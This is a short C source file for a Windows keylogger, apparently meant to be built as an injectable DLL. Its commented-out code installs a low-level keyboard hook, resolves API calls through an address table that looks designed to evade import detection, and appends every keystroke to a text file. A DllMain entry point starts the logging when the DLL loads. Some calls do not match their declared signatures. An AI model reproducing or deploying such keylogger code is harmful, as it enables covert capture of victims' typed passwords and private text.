#include "keylogger.h"
//ADDRESS_TABLE* GLOBAL_ADDRESS_TABLE = InitAddressTable();

//HOOKPROC ProcessKeystroke(int code, WPARAM wParam, LPARAM lParam){
//    DWORD virtualKeyCode = ((KBDLLHOOKSTRUCT*)lParam)->vkCode;
//    FILE *filePointer = GLOBAL_ADDRESS_TABLE->_fopen("keystrokes.txt", "a+");
//    if (filePointer != NULL){
//        GLOBAL_ADDRESS_TABLE->_fprintf(filePointer, "%c", GLOBAL_ADDRESS_TABLE->_MapVirtualKeyA(virtualKeyCode, 2)); // MAPVK_VK_TO_CHAR
//        GLOBAL_ADDRESS_TABLE->_fclose(filePointer);
//    }
//    return 0;
//}
//
//LPTHREAD_START_ROUTINE Keylogger(MSG *msg, BOOL* runThread, HHOOK* hookHandle){
//    //printf("Keylogging started... tracking keystrokes");
//    hookHandle = GLOBAL_ADDRESS_TABLE->_SetWindowsHookEx(13,  (HOOKPROC) ProcessKeystroke, NULL, 0); //WH_KEYBOARD_LL
//    if (hookHandle == NULL){
//        //printf("Failed to install hook handle.");
//        return  (LPTHREAD_START_ROUTINE) 1;
//    }
//    while (GLOBAL_ADDRESS_TABLE->_GetMessage( msg, NULL, 0, 0)) {
//        GLOBAL_ADDRESS_TABLE->_TranslateMessage(msg);
//        GLOBAL_ADDRESS_TABLE->_DispatchMessage(msg);
//    }
//    return (LPTHREAD_START_ROUTINE) 0;
//}

//int DllMain(HINSTANCE hinstDLL, DWORD fdwReason, LPVOID lpvReserved){
//    if (fdwReason == DLL_PROCESS_ATTACH)
//    {
//        MessageBoxA(
//            NULL,
//            "DLL Loaded",
//            "Success",
//            MB_OK
//        );
//    }
//    printf("Attempting to track key strokes!");
//    Keylogger();
//    return 0;
//}